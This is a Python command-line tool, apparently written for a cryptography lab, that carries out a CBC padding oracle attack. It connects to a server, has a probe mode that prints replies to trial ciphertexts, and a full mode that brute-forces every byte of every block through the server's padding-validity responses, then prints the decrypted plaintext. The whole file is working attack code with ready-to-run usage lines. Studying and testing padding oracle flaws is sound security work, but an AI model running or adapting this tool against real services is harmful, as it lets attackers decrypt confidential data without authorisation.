#!/usr/bin/env python3
"""
Padding Oracle Attack Tool

Modes:
 - --probe: Send trial ciphertexts and print server replies for inspection
 - default: Perform full multi-block padding oracle attack using validator token

Usage:
  python3 attack_probe_and_attack.py --host 10.9.0.80 --port 6000 --probe
  python3 attack_probe_and_attack.py --host 10.9.0.80 --port 6000 --validator "Valid"
"""
import socket
import argparse
from binascii import hexlify, unhexlify

BLOCK_SIZE = 16


def xor_bytes(a, b):
    """XOR two byte sequences."""
    return bytes(x ^ y for x, y in zip(a, b))


class PaddingOracle:
    """Padding oracle client that connects to a server and queries ciphertext validity."""
    
    def __init__(self, host, port, timeout=5.0):
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock.settimeout(timeout)
        self.sock.connect((host, port))
        
        # Receive initial ciphertext from server
        data = self.sock.recv(8192)
        if not data:
            raise RuntimeError("No data from server on connect")
        
        self.ciphertext_hex = data.decode(errors='ignore').strip()
        self.ciphertext = unhexlify(self.ciphertext_hex)
    
    def query(self, ciphertext_bytes):
        """Send ciphertext to server and return response."""
        self.sock.send(hexlify(ciphertext_bytes) + b'\n')
        try:
            response = self.sock.recv(8192)
            return response.decode(errors='ignore').strip()
        except socket.timeout:
            return "<TIMEOUT>"
    
    def close(self):
        try:
            self.sock.close()
        except:
            pass


def is_valid_padding(response, validator_token=None):
    """Check if response indicates valid padding."""
    if not response:
        return False
    
    if validator_token:
        return validator_token in response
    
    # Try strict match first
    if "Valid" in response:
        return True
    
    # Fallback to tolerant checks
    lower_resp = response.strip().lower()
    if "valid" in lower_resp:
        return True
    if ("ok" in lower_resp and "not" not in lower_resp) or (lower_resp == "1"):
        return True
    
    return False


def split_into_blocks(data):
    """Split data into BLOCK_SIZE chunks."""
    return [data[i:i+BLOCK_SIZE] for i in range(0, len(data), BLOCK_SIZE)]


def probe_server(oracle, num_trials=16):
    """Probe server with trial ciphertexts and print raw responses."""
    blocks = split_into_blocks(oracle.ciphertext)
    iv = blocks[0]
    c1 = blocks[1]
    c2 = blocks[2] if len(blocks) > 2 else bytearray(BLOCK_SIZE)
    
    print("Ciphertext (hex):", oracle.ciphertext_hex)
    print("IV:", iv.hex())
    print("C1:", c1.hex())
    
    if len(blocks) > 2:
        print("C2:", c2.hex())
    else:
        print("Only two blocks (IV+C1). Probing with IV+C1 as target.")
    
    print(f"\nPROBE: Sending trials for K=1 (last byte) i=0..{num_trials-1}")
    print("Raw server replies:\n")
    
    modified_block = bytearray(BLOCK_SIZE)
    for i in range(num_trials):
        modified_block[BLOCK_SIZE - 1] = i
        trial = iv + bytes(modified_block) + (c2 if len(blocks) > 2 else c1)
        response = oracle.query(trial)
        print(f"i=0x{i:02x} -> {repr(response)}")
    
    print("\nProbe complete. Use a validator token from above (e.g. 'Valid').")


def recover_single_block(oracle, iv, prev_block, curr_block, validator_token, verbose):
    """Recover plaintext for a single block using padding oracle attack."""
    decrypted = bytearray(BLOCK_SIZE)
    modified_block = bytearray(BLOCK_SIZE)
    
    for padding_length in range(1, BLOCK_SIZE + 1):
        found = False
        
        # Set previously discovered bytes to produce correct padding
        for j in range(1, padding_length):
            idx = BLOCK_SIZE - j
            modified_block[idx] = decrypted[idx] ^ padding_length
        
        # Try all possible byte values
        for byte_value in range(256):
            modified_block[BLOCK_SIZE - padding_length] = byte_value
            trial = iv + bytes(modified_block) + curr_block
            response = oracle.query(trial)
            
            if is_valid_padding(response, validator_token):
                decrypted[BLOCK_SIZE - padding_length] = byte_value ^ padding_length
                if verbose:
                    idx = BLOCK_SIZE - padding_length
                    print(f"[+] K={padding_length:02d} i=0x{byte_value:02x} -> "
                          f"D[{idx}] = 0x{decrypted[idx]:02x}")
                found = True
                break
        
        if not found:
            raise RuntimeError(
                f"No valid byte found for K={padding_length}. "
                f"Try running --probe to inspect raw replies."
            )
    
    plaintext = xor_bytes(bytes(decrypted), prev_block)
    return plaintext


def decrypt_all_blocks(oracle, validator_token, verbose):
    """Decrypt all ciphertext blocks using padding oracle attack."""
    blocks = split_into_blocks(oracle.ciphertext)
    iv = blocks[0]
    plaintext = bytearray()
    
    for block_idx in range(1, len(blocks)):
        prev_block = blocks[block_idx - 1]
        curr_block = blocks[block_idx]
        
        if verbose:
            print(f"\nDecrypting block {block_idx} (prev block idx {block_idx - 1})")
        
        block_plaintext = recover_single_block(
            oracle, iv, prev_block, curr_block, validator_token, verbose
        )
        plaintext += block_plaintext
        
        if verbose:
            print(f"Recovered block {block_idx} hex: {block_plaintext.hex()}")
    
    return bytes(plaintext)


def remove_padding(data):
    """Remove PKCS#5/7 padding if present."""
    if not data:
        return data, False
    
    pad_length = data[-1]
    if 1 <= pad_length <= BLOCK_SIZE and data.endswith(bytes([pad_length]) * pad_length):
        return data[:-pad_length], True
    
    return data, False


def format_plaintext(data):
    """Format plaintext for display (replace non-printables with '.')."""
    return ''.join(chr(b) if 32 <= b <= 126 else '.' for b in data)


def main():
    parser = argparse.ArgumentParser(description="Padding Oracle Attack Tool")
    parser.add_argument("--host", default="10.9.0.80", help="Target host")
    parser.add_argument("--port", type=int, default=6000, help="Target port")
    parser.add_argument("--probe", action="store_true", 
                       help="Probe mode: print raw server replies")
    parser.add_argument("--validator", default=None,
                       help="Exact substring for valid padding reply (case-sensitive)")
    parser.add_argument("--trials", type=int, default=16,
                       help="Number of probe trials (default: 16)")
    parser.add_argument("--verbose", action="store_true", help="Verbose output")
    args = parser.parse_args()
    
    print(f"Connecting to {args.host}:{args.port}...")
    oracle = PaddingOracle(args.host, args.port)
    print("Received ciphertext (hex):", oracle.ciphertext_hex)
    
    try:
        if args.probe:
            probe_server(oracle, num_trials=args.trials)
            return
        
        # Determine validator token
        validator = args.validator
        if not validator:
            print("No --validator specified. Using strict 'Valid' token with fallback.")
            validator = "Valid"
        
        # Perform attack
        recovered = decrypt_all_blocks(oracle, validator, args.verbose)
        
        # Remove padding
        stripped, padding_found = remove_padding(recovered)
        if padding_found:
            print(f"\nDetected and removed padding length {recovered[-1]}")
        else:
            print("\nNo standard padding detected (or wrong validator).")
        
        # Display results
        print("\nFINAL plaintext (hex):")
        print(recovered.hex())
        print("\nFINAL plaintext (ASCII, '.' for non-printables):")
        print(format_plaintext(stripped))
    
    finally:
        oracle.close()


if __name__ == "__main__":
    main()
